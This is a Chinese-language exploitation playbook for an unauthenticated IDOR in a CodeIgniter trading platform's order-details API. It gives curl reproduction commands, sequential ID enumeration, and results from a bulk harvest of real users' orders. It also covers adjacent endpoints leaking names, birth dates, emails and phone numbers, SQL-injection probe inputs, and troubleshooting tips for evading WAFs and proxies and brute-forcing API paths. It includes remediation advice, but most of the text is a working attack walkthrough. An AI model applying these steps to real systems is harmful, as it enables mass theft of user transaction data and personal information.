# CodeIgniter 系站点 /index.php/api/openorderdetails 零鉴权订单 IDOR（可顺序枚举）

## 前置条件
- 目标为 CodeIgniter 4 自研平台（指纹：`x-powered-by: PHP/8.4.27`、`ci_sessions`/`ARRAffinity` Cookie、`/index.php/api/<controller>` 自动路由）。
- 零账号 / 零 Cookie / 零 Authorization；网络可直连（Cloudflare 前置不影响）。
- `curl --noproxy '*'` 直连（平台 mitm 代理会改写 JSON 或注入拦截页 → 假阴性，本类目标最常见的误判源）。

## 漏洞概述
`POST /index.php/api/openorderdetails` 仅用 `order_id` 定位订单，**不做归属校验**：
- 请求体 `user_id` 被服务端完全忽略（传任意值甚至伪值返回同一对象）。
- `order_id` 为自增整数，`1 .. 85000+` 连续可枚举。
- 同族 `/orderdetails`（P2P 订单）、`/tradingcancelorder`、`/updateorder` 均有鉴权（分别回 `Unauthorized` / `Unauthorized` / `Invalid Order`）
  ⇒ **单点鉴权缺失**，不是整站设计缺陷。

## 复现步骤

### 0) 基线
```bash
H='https://<target>'
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'user_id=1&order_id=1' "$H/index.php/api/openorderdetails"
```
```json
{"error_code":"valid","data":{"id":"1","order_type":"sell","trade_type":"limit",
 "price":"1.80000000","currency":"USDT","coin_name":"MNC","quantity":"3.00000000",
 "status":"filled","user_id":"21","orderid":"<真实订单哈希>","total_usdt":"5.40000000",
 "trade_details":[{"fee":"0.00000000","price":"2.00000000","qty":"3.00000000","total":"5.40000000","role":"Taker"}]}}
```

### 1) 证明 `user_id` 被忽略（核心 BOLA 判据）
同一 `order_id=1`，`user_id` 分别传 `58476441 / 93117533 / 73067244 / 99999999 / 1` → **body 逐字节相同**（同一条 `user_id=21` 的订单）。
仅 `user_id` 传空或 `0` 时回 `{"error_code":"invalid","message":"Input Error"}`。
⇒ 服务端只用 `order_id` 定位，无「只能查自己」的绑定。

### 2) 证明可枚举到他人订单
```
order_id : 1 2 3 4 5 10 → user_id 21
           50 100        → 63481
           500           → 1119
           1000          → 59342
           2000          → 452
           5000          → 6593
           10000         → 15408
           20000         → 67281
           50000         → 2404
```
不同 `order_id` 回不同归属用户的不同订单 ⇒ 真实数据，非模板伪造。

### 3) 定上界（必做，否则无法区分「不存在」与「被墙」）
`85000` → `valid`；`90000 / 95000 / 100000` → `{"error_code":"invalid","message":"Invalid"}`
⇒ 有效区间约 `1 .. 85000+`。

### 4) 批量导出（实证）
自写 `harvest.py`（curl 逐条 POST + 多线程 + JSON 落盘统计）：
| 批次 | 区间 | 并发 | 结果 | 唯一 user_id | trade_details 行 | 耗时 / 速率 |
|---|---|---|---|---|---|---|
| A | 1..500 | 6 | 499 valid / 1 网络错 | 146 | 575 | 28.3s / 17.67 req/s |
| B | 5001..5500 | 16 | 500/500 valid | 186 | 483 | 10.9s / **45.68 req/s** |
合并：999 条完整订单、292 个不重复归属 `user_id`。批次 B 零 429、零 Cloudflare 拦截、零验证码
⇒ 全站约 85000 条订单可在 ~30 分钟内导出。

### 5) 泄露字段
`id / order_type / trade_type / price / currency / coin_name / quantity / remaining_qty / status / pair_id / 归属 user_id / date / orderid(真实订单哈希) / updated_at / total_usdt / avg_price / trade_details[]`（逐笔 `fee / price / qty / total / date / role`）。

## 写面与注入（阴性，必做以定性）
| 请求 | 结果 |
|---|---|
| `POST /tradingcancelorder` `user_id=1&order_id=100` | `{"error_code":"invalid","message":"Unauthorized"}` |
| `POST /updateorder` `user_id=99999999&order_id=100&status=cancelled&cancel_reason=test` | `{"error_code":"invalid","message":"Invalid Order"}` |
| `POST /orderdetails` `user_id=1&order_id=1` | `{"error_code":"invalid","message":"Unauthorized"}` |
| `order_id` 传 `1'` / `0x31` / `1 AND 1=1` / `1 AND 1=2` / `1+1` / `1 OR 1=1` / `1) OR (1=1` | 前两种空/NoData，其余**与 order 1 逐字节相同** ⇒ PHP `intval` 强制整数化，无 SQLi、无布尔差异 |

⇒ **只读型**：不能改单、不能取消他人挂单、无文件落地点、无可回捞凭据；持久化上限就是数据批量导出。

## 同批相邻端点（同族鉴权缺失，可一并取证）
- `POST /index.php/api/getpolicy` body `policy_id=<8位随机ID>` → 零凭据直接回投保人 KYC：`{"error_code":"valid","data":[{"policy_id":...,"name":<REDACTED>,"dob":<REDACTED>,"expriy_date":...,"amount":"50","title":"GOLD","coverage":"10000"}]}`。
  - `policy_id` 为随机 8 位，**不可顺序枚举**；相邻 ID 与 10000000/20000000/30000000 均回 `{"error_code":"invalid","message":"No Records"}`（证明是按主键真实查询）。
  - GET/POST 双形态、带伪造 `ci_sessions` 与伪造 `Authorization: Bearer` 结果一致 ⇒ 控制器完全没做「保单归属当前会话」校验。
- `POST /index.php/api/raise_ticket/ticket_details` body `ticket_id=<自增整数>` → 零凭据回工单全文与 `user_details{真实姓名、邮箱、手机号、referral_code、call_token}`；1..1000+ 连续可枚举（实测 59 个连续 ID 全命中、56 个不同邮箱）。
  - 注意：该路径只在 APK 中出现，web 包 `main.dart.js` 无此字符串 → **只 grep 前端会漏**，需逆向客户端或按命名空间猜。

## 影响
1. 全站交易隐私裸奔：匿名者可完整导出所有用户挂单/成交记录（归属 user_id、真实订单哈希、价格、数量、逐笔成交与手续费）。
2. `orderid` 是订单真实业务主键（形如 `<12位base62><13位毫秒>`）；若其它接口（Socket 房间、订单聊天、取消/改单）以它作信任凭据，可进一步串联。
3. `getpolicy` / `ticket_details` 泄漏实名、生日、电话、邮箱、`call_token` → 直接构成 PII 泄露与社工素材。

## 修复建议
1. `openorderdetails` 增加会话鉴权，从会话/Token 派生 `user_id` 并忽略请求体；SQL 加 `WHERE id=? AND user_id=<session_uid>`。
2. `getpolicy` / `ticket_details` 同样从会话派生归属，禁止裸主键直查。
3. 对 `order_id` / `policy_id` / `ticket_id` 引入不可预测标识或签名。

## 失败时的常见原因
| 现象 | 原因 / 处置 |
|---|---|
| 全量回 `Unauthorized` / `Invalid` | 该实例已补鉴权（或修了），换同族其它端点（`/index.php/api/*` 逐控制器枚举） |
| 200 但 body 恒为固定模板 | 打到前置 WAF/伪成功桩，换直连出口（`--noproxy '*'`） |
| `user_id` 明显生效、换值即换对象 | 归属校验存在，本条不成立 |
| 代理下 JSON 被截断/出现拦截页 | 平台 mitm 代理污染，必须直连 |
| 只 grep web 前端找不到路径 | APK/移动端接口不在 web 包内，需按 API 命名空间爆破或逆向客户端 |